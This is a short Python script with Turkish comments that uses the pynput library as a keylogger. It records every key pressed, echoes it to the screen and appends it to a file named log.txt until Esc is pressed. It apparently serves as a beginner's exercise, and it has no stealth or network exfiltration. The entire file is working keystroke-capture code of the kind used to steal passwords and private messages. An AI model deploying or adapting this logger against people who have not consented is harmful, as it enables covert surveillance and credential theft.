import pynput.keyboard

def tusa_basildiginda(tus):
    try:
        # Bastığın harfi ekrana yazdırır
        print(f"Basılan tuş: {tus.char}")
        
        with open("log.txt", "a") as dosya:
            dosya.write(str(tus.char))
            
    except AttributeError:
        print(f"Özel tuş: {tus}")
        with open("log.txt", "a") as dosya:
            dosya.write(f" [{tus}] ")

def tus_birakildiginda(tus):
    # Eğer basılan tuş 'Esc' ise programı durdur
    if tus == pynput.keyboard.Key.esc:
        print("\n[!] Programdan çıktı")
        return False

# Dinleyici kısmına 'on_release' parametresini ekledim
with pynput.keyboard.Listener(on_press=tusa_basildiginda, on_release=tus_birakildiginda) as dinleyici:
    dinleyici.join()
